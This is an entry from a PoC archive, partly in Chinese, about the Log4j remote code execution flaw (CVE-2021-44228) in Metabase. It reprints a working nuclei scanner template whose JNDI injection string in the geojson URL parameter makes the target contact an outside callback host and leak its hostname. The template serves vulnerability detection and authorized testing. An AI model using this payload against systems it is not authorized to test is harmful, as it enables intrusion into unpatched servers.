---
title: 'metabase-log4j-rce: Metabase - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: metabase
product: Metabase
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/metabase-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/lKCdtuTvSFiHTDdovBgAR6PbCvxqUZHCsfEotpB5RWo4FYp1f0udTe2UGG-7rGbEmA_ayw0VoA4T4fC-4vBmhCRy6Mqvqzt621u-ibfWVoieZjSE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/metabase-log4j-rce.yaml
- https://github.com/metabase/metabase/security/advisories/GHSA-vmm4-cwrm-38rj
- https://discourse.metabase.com/t/log4j-zero-day-on-metabase/17915
- https://discourse.metabase.com/t/urgent-security-upgrade-for-metabase/17958
- https://www.cybersecurity-help.cz/vdb/SB2021121313
- https://www.cybersecurity-help.cz/vdb/SB2021121706
---

# metabase-log4j-rce: Metabase - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lKCdtuTvSFiHTDdovBgAR6PbCvxqUZHCsfEotpB5RWo4FYp1f0udTe2UGG-7rGbEmA_ayw0VoA4T4fC-4vBmhCRy6Mqvqzt621u-ibfWVoieZjSE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metabase
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Metabase is susceptible to remote code execution due to an incomplete patch in Apache Log4j 2.15.0 in certain non-default configurations. A remote attacker can pass malicious data and perform a denial of service attack, exfiltrate data, or execute arbitrary code.

## PoC

```yaml
id: metabase-log4j-rce

info:
  name: Metabase - Remote Code Execution (Apache Log4j)
  author: DhiyaneshDK
  severity: critical
  description: Metabase is susceptible to remote code execution due to an incomplete patch in Apache Log4j 2.15.0 in certain non-default configurations. A remote attacker can pass malicious data and perform a denial of service attack, exfiltrate data, or execute arbitrary code.
  reference:
    - https://www.cybersecurity-help.cz/vdb/SB2021121706
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Metabase"
  tags: cve,cve2021,rce,jndi,log4j,metabase,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/geojson?url=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.url.{{interactsh-url}}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Invalid GeoJSON file location:'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a0047304502205313ccd11082976f7dc4a819ac3c4c2d4553ae2422c6aee3e1ed21d1cd8012c1022100984ddeae680c4dfffea69abe296ca89431974845ba4f20b5dd6ddda1f1de1864:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metabase-log4j-rce-metabase-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_metabase-log4j-rce-metabase-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/metabase-log4j-rce.yaml
- https://github.com/metabase/metabase/security/advisories/GHSA-vmm4-cwrm-38rj
- https://discourse.metabase.com/t/log4j-zero-day-on-metabase/17915
- https://discourse.metabase.com/t/urgent-security-upgrade-for-metabase/17958
- https://www.cybersecurity-help.cz/vdb/SB2021121313
- https://www.cybersecurity-help.cz/vdb/SB2021121706
